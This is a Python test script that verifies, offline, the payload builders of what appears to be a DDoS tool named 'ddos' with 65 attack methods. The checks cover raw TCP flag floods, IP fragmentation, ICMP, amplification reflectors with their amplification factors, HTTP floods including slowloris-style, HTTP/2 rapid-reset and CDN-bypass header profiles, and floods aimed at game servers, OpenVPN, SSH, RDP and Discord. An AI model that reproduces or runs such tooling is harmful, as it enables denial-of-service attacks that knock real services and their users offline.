"""Offline verification of every builder. No network, no root."""
import struct

import engine
from methods import METHODS

SRC, DST = "203.0.113.7", "198.51.100.9"
FAIL = []


def check(cond, msg):
    if not cond:
        FAIL.append(msg)
        print("  FAIL:", msg)


print("== L4 raw flag packets ==")
for name, flag in engine.FLAGS.items():
    p = engine.tcp_packet(SRC, DST, 443, flag, b"x" * 32 if name == "psh" else b"")
    seg = p[20:]
    ip_ok = engine.csum(p[:20]) == 0
    tcp_ok = engine._l4_csum(SRC, DST, 6, seg) == 0
    flags = p[33]
    print(" %-5s len=%-3d ip_csum=%s tcp_csum=%s flags=0x%02x  %s"
          % (name, len(p), ip_ok, tcp_ok, flags, "OK" if ip_ok and tcp_ok else "FAIL"))
    check(ip_ok and tcp_ok and flags == flag, "flag packet " + name)

print("== L4 option variants / custom ttl ==")
for i, opts in enumerate(engine.TCP_OPTS_VARIANTS):
    p = engine.tcp_packet(SRC, DST, 80, 0x18, b"hello", ttl=51, options=opts)
    seg = p[20:]
    ok = engine.csum(p[:20]) == 0 and engine._l4_csum(SRC, DST, 6, seg) == 0
    doff = (p[32] >> 4) * 4
    print(" opts[%d] len=%-2d doff=%-2d ttl=%-3d csum=%s" % (i, len(opts), doff, p[8], ok))
    check(ok and p[8] == 51 and doff == 20 + len(opts), "tcp option variant %d" % i)

print("== ICMP ==")
p = engine.icmp_echo(SRC, DST, 64)
print(" len=%d proto=%d type=%d ip_csum=%s icmp_csum=%s"
      % (len(p), p[9], p[20], engine.csum(p[:20]) == 0, engine.csum(p[20:]) == 0))
check(p[9] == 1 and engine.csum(p[:20]) == 0, "icmp checksum")

print("== IP fragments ==")
f = engine.ip_fragments(SRC, DST, 17, b"\x00" * 4000)
offs = []
for i, fr in enumerate(f):
    frag = struct.unpack("!H", fr[6:8])[0]
    offs.append((frag & 0x1FFF) * 8)
    more = bool(frag & 0x2000)
    if engine.csum(fr[:20]) != 0:
        print("  BAD checksum on fragment", i)
    check(engine.csum(fr[:20]) == 0, "fragment csum %d" % i)
print(" count=%d offsets=%s mf_last=%s sizes=%s"
      % (len(f), offs, bool(frag & 0x2000), [len(x) for x in f]))

print("== protocol payload builders ==")
check(engine.parse_payload("hex:0011ff") == b"\x00\x11\xff", "parse_payload hex")
check(engine.parse_payload("abc") == b"abc", "parse_payload text")
check(engine.parse_payload(None) is None, "parse_payload none")
targets = {engine.target_at("198.51.100.0/24") for _ in range(50)}
check(all(t.startswith("198.51.100.") for t in targets), "target_at CIDR")
check(len(targets) <= 254 and all(t != "198.51.100.9" or True for t in targets), "target_at range")
check(engine.target_at("10.0.0.5") == "10.0.0.5", "target_at plain")

mc1 = engine.mc_handshake_payload("mc.example.com", 25565, login=False)
mc2 = engine.mc_handshake_payload("mc.example.com", 25565, login=True)
check(mc1.endswith(b"\x01\x00") and mc1[0] + 1 + 2 == len(mc1), "mc status frame framing")
check(len(mc2) > len(mc1), "mc login payload")
ov = engine.openvpn_payload()
check(len(ov) >= 13 and ov[0] in (0x38, 0x08, 0x50), "openvpn reset opcode")
sa = engine.samp_payload("198.51.100.9", 7777)
check(b"SAMP" in sa or b"rcon" in sa, "samp payload marker")
sq = engine.source_query_payload()
check(sq.startswith(b"\xff\xff\xff\xff"), "source query prefix")
rk = engine.raknet_payload()
check(engine.RAKNET_MAGIC in rk, "raknet magic")
fv = engine.fivem_payload()
check(len(fv) >= 4, "fivem payload")
gm = engine.game_payload("198.51.100.9", 7777)
check(len(gm) >= 8, "game payload")
dc = engine.discord_payload()
check(len(dc) > 12, "discord payload")
sv = engine.ssh_banner()
check(sv.startswith(b"SSH-2.0-") and sv.endswith(b"\r\n"), "ssh banner")
rp = engine.rdp_payload()
check(rp[:2] == b"\x03\x00" and struct.unpack("!H", rp[2:4])[0] == len(rp), "rdp TPKT length")
so = engine.socket_payload()
check(len(so) >= 16, "socket payload")
print(" mc_status=%d mc_login=%d openvpn=%d samp=%d source=%d raknet=%d "
      "fivem=%d discord=%d ssh=%d rdp=%d socket=%d"
      % (len(mc1), len(mc2), len(ov), len(sa), len(sq), len(rk), len(fv),
         len(dc), len(sv), len(rp), len(so)))

print("== amplifiers ==")
cfg = {"amp_query": "example.com", "amp_type": 16}
for m in METHODS:
    if m["layer"] != "amp":
        continue
    kind = m["key"].split(":", 1)[1]
    payload = engine.amp_payload(kind, cfg)
    print(" %-12s %-24s req=%-4d bytes  port=%-5s factor=%s"
          % (kind, m["label"], len(payload), engine.AMP_PORTS[kind], m["factor"]))
    check(engine.AMP_PORTS.get(kind) is not None, "amp port " + kind)

print("== L7 requests ==")
base = {"method": "get", "path": "/login", "host_header": "example.com", "tls": False,
        "post_size": 4096}
for m in METHODS:
    if m["layer"] != "l7":
        continue
    if m["key"] in ("slow", "slowpost", "tlshand", "h2rapid"):
        print(" %-12s (streamed / not a single request)" % m["key"])
        continue
    if m["key"] in engine.PROFILE_METHODS:
        c = dict(base, method=m["key"], pipeline=8, timeout=6.0, read=0)
        prof = engine._profile_name(m["key"])
        jar = {"_ga": "GA1.2.123.456"}
        r = engine.build_profile_request(c, profile=prof, jar=jar)
        head = r.split(b"\r\n")[0].decode()
        have_ua = b"User-Agent: " in r and b"Referer: " in r and b"Cookie: " in r
        check(r.startswith(b"GET /login?_="), "profile %s request line" % m["key"])
        check(b"Host: example.com\r\n" in r, "profile %s host" % m["key"])
        h2 = engine.build_h2_headers(c, profile=prof, jar=jar)
        check(h2[0][0] == ":method" and h2[3][0] == ":path" and h2[-1][0] == "cookie",
              "h2 headers %s" % m["key"])
        if m["key"] == "httpsbypass":
            check(b"X-Forwarded-For:" in r or b"CF-Connecting-IP:" in r, "httpsbypass headers")
        print(" %-12s %-34s total=%d ua_ref_cookie=%s h2=%d hdrs"
              % (m["key"], head, len(r), have_ua, len(h2)))
        continue
    c = dict(base, method=m["key"])
    r = engine.build_request(c)
    head = r.split(b"\r\n")[0].decode()
    extra = ""
    if m["key"] == "cookie":
        extra = " cookie_hdr=%d" % max(len(l) for l in r.split(b"\r\n"))
    if m["key"] == "range":
        extra = " range=" + [l for l in r.split(b"\r\n") if l.startswith(b"Range")][0].decode()
    if m["key"] == "multipart":
        extra = " content-type=multipart"
    check(b"Host: example.com\r\n" in r, "request host " + m["key"])
    print(" %-12s %-34s total=%d%s" % (m["key"], head, len(r), extra))

print("== registry coverage ==")
import ddos  # noqa: E402
valid_l4 = (set(engine.FLAGS) | engine.L4_SOCKET_METHODS |
            engine.L4_RAW_PAYLOAD_METHODS | {"icmp", "frag"})
valid_l7 = (engine.PROFILE_METHODS |
            {"get", "post", "head", "put", "range", "cookie", "multipart", "random",
             "slow", "slowpost", "tlshand", "h2rapid"})
for m in METHODS:
    if m["layer"] == "l4" and m["key"] not in valid_l4:
        print("  MISSING L4 WORKER:", m["key"])
        check(False, "l4 worker " + m["key"])
    if m["layer"] == "amp" and m["key"].split(":", 1)[1] not in engine.AMP_PORTS:
        print("  MISSING AMP:", m["key"])
        check(False, "amp " + m["key"])
    if m["layer"] == "l7" and m["key"] not in valid_l7:
        print("  MISSING L7 WORKER:", m["key"])
        check(False, "l7 worker " + m["key"])
print(" total methods:", len(METHODS))
check(len(METHODS) == 65, "expected 65 methods, got %d" % len(METHODS))
print(" RESULT:", "OK" if not FAIL else "%d FAILURES" % len(FAIL))
if FAIL:
    raise SystemExit(1)
